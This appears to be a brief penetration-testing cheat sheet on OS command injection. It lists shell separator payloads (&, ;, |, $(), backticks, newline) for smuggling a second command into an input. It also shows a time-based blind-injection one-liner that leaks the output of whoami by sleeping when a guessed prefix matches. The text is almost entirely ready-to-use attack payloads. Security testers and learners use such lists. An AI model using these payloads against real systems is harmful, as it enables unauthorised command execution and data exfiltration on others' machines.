# Command Injection

Basic payloads:

```shell
& command &
&& command &&
; command ;
| command |
|| command ||
; $(subcommand) ;
; `subcommand` ;

# newline
0x0a 
\n
```

Time-base feedback for Blind OS command-injection to exfiltrate data, eventually URL Encoded:

```bash
# > whoami
# jack

c=$(whoami) && if [[ "$c" =~ "ja" ]]; then sleep 2;fi 
```

